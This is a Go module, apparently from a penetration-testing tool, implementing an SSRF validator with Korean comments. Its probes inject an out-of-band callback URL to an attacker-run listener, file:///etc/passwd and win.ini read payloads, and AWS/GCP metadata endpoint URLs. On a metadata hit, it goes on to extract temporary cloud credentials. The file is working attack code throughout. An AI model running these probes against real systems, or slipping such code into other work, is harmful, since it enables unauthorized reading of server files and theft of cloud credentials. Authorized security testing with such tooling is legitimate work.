package validators

import (
	"context"
	"fmt"
	"net/http"
	"strings"
	"time"
)

// SSRFOOB은 대역 외 콜백의 접속 인터페이스입니다: 도구 계층은 listener.Manager로 이를 구현합니다(임시 리스너 시작,
// 타임아웃으로 세션 Preview에 token 포함 여부를 조회), validators 패키지는 순수 함수로 유지한다.
type SSRFOOB struct {
	// Base는 콜백 URL 접두사(token 미포함)이며, 형식은 http://<LHOST>:<LPORT>이다.
	// 비어 있음 = 외부 전송 불가(출구 해석 미설정/리스닝 사용 불가), OOB 프로브 건너뜀.
	Base string
	// Note는 대역 외 채널을 사용할 수 없을 때의 설명입니다(결과 Note로 그대로 전달됨).
	Note string
	// Wait는 OOB 대기 시간입니다(<=0이면 기본 8s 사용).
	Wait time.Duration
	// WaitOOB 는 콜백 연결 적중을 블로킹 대기합니다: true 를 반환하면 token 을 가진 연결이 있음을 의미합니다. 도구 계층에서 조회
	// listener 세션 Preview 구현.
	WaitOOB func(token string, timeout time.Duration) bool
}

// RunSSRF는 SSRF 유형을 검증하며, 세 그룹의 프로브:
//  1. OOB 유형——파라미터 인젝션으로 콜백 URL(http://cb/<token>)을 주입하고, 대상 측이 요청을 보내면 바로 적중합니다
//     (가장 신뢰할 수 있는 실행 수준 증거); 대역 외 채널이 사용 가능해야 합니다.
//  2. 파일 읽기 응답형——file:///etc/passwd 등 프로브, 응답에 강한 특징이 포함됐다고 단언; 응답이 있으면
//     다시 읽는 것 자체가 강한 신호다.
//  3. 클라우드 메타데이터형——169.254.169.254 등의 프로브, 응답에 ami-/instance-id 특징이 포함된다고 단언합니다.
//
// verdict: OOB 적중 → pass; 응답의 강한 특징 적중 → pass(note에 유형 명시);
// 전부 미탐지 → fail (SSRF 없음을 의미하지 않으며, 이 그룹 프로브가 찾아내지 못했을 뿐).
func RunSSRF(ctx context.Context, client *http.Client, targetURL, param, token string, oob SSRFOOB) *Result {
	var probes []ProbeResult

	// 1) OOB 역연결(최우선; 적중 즉시 종료)
	if oob.Base != "" && oob.WaitOOB != nil {
		oobURL := oob.Base + "/" + token
		for _, u := range probeURLs(targetURL, param, []string{oobURL}) {
			_, _, _, _ = probeGet(ctx, client, u) // 인젝션 트리거(응답 내용은 상관없음)
		}
		wait := oob.Wait
		if wait <= 0 {
			wait = 8 * time.Second
		}
		hit := oob.WaitOOB(token, wait)
		probes = append(probes, ProbeResult{
			Name: "oob_callback", Injected: oobURL, Hit: hit,
			Detail: verdictText(hit,
				"대상 측이 콜백 주소로 요청을 시작함(OOB 세션이 프로브 token을 캡처함) — SSRF 실행 수준 증거",
				fmt.Sprintf("%s 내에 콜백 연결이 감지되지 않음", wait.Truncate(time.Millisecond)),
			),
		})
		if hit {
			return joinProbes("ssrf", token, probes, "OOB 적중: 대역 외 실행급 증거.")
		}
	}

	// 2) 파일 읽기 응답형 (SSRF-with-response의 가장 흔한 형태)
	type respProbe struct {
		name    string
		value   string
		signals []string
	}
	fileProbes := []respProbe{
		{"file_passwd", "file:///etc/passwd", []string{"root:x:0:0", "root:x:0"}},
		{"file_win", "file:///c:/windows/win.ini", []string{"[fonts]", "[extensions]"}},
	}
	for _, fp := range fileProbes {
		for _, u := range probeURLs(targetURL, param, []string{fp.value}) {
			body, _, _, err := probeGet(ctx, client, u)
			hit := err == nil && containsAny(body, fp.signals)
			probes = append(probes, ProbeResult{
				Name: fp.name, Injected: fp.value, Hit: hit,
				Detail: verdictText(hit,
					"응답에 읽기 내용 강한 특징 포함("+firstHit(body, fp.signals)+"）—SSRF 파일 읽기 확인",
					"응답에 파일 내용 특징이 없음",
				),
			})
			if hit {
				return joinProbes("ssrf", token, probes, "응답 회수형 적중: 대상이 내부/로컬 리소스 내용을 응답에 담아 반환했습니다.")
			}
		}
	}

	// 3) 클라우드 메타데이터 유형
	metaProbes := []respProbe{
		{"meta_aws", "http://169.254.169.254/latest/meta-data/", []string{"ami-", "instance-id", "iam/security-credentials"}},
		{"meta_gcp", "http://metadata.google.internal/computeMetadata/v1/", []string{"computeMetadata", "instance"}},
	}
	var creds []CloudCredentials
	for _, mp := range metaProbes {
		for _, u := range probeURLs(targetURL, param, []string{mp.value}) {
			body, _, _, err := probeGet(ctx, client, u)
			hit := err == nil && containsAny(body, mp.signals)
			probes = append(probes, ProbeResult{
				Name: mp.name, Injected: mp.value, Hit: hit,
				Detail: verdictText(hit,
					"응답에 클라우드 메타데이터 특성 포함 — SSRF가 클라우드 메타데이터 서비스에 도달",
					"응답 메타데이터 특징 없음",
				),
			})
			if hit {
				// 클라우드 메타데이터 자격 증명 심층 추출(v0.4.93 능력 영역 #11): 임시 자격 증명을 강력한 증거로 추출합니다.
				creds = ProbeCloudMeta(ctx, client, mp.value, mapName(mp.name))
				if len(creds) > 0 {
					r := joinProbes("ssrf", token, probes, "클라우드 메타데이터가 적중되었고 자격 증명이 추출되었습니다(credentials 필드 참조).")
					r.Credentials = creds
					return r
				}
				return joinProbes("ssrf", token, probes, "클라우드 메타데이터 적중: 클라우드 자격 증명 유출 경로로 영향 평가(자격 증명 심층 획득 실패, 전체 SSRF 페이로드 수동 실행 가능).")
			}
		}
	}
	note := ""
	if oob.Note != "" {
		note = oob.Note
	}
	return joinProbes("ssrf", token, probes, note)
}

// mapName은 프로브 이름을 클라우드 제공자에 매핑합니다(자격 증명 심층 조회 진입점용).
func mapName(probeName string) string {
	if strings.HasPrefix(probeName, "meta_gcp") {
		return "gcp"
	}
	return "aws"
}

// containsAny는 응답에 강한 특징이 하나라도 포함되는지 판단합니다.
func containsAny(body string, signals []string) bool {
	for _, s := range signals {
		if s != "" && stringsContains(body, s) {
			return true
		}
	}
	return false
}

// firstHit는 첫 번째로 일치한 시그니처 문자열을 반환합니다(결론 문구용).
func firstHit(body string, signals []string) string {
	for _, s := range signals {
		if s != "" && stringsContains(body, s) {
			return s
		}
	}
	return ""
}
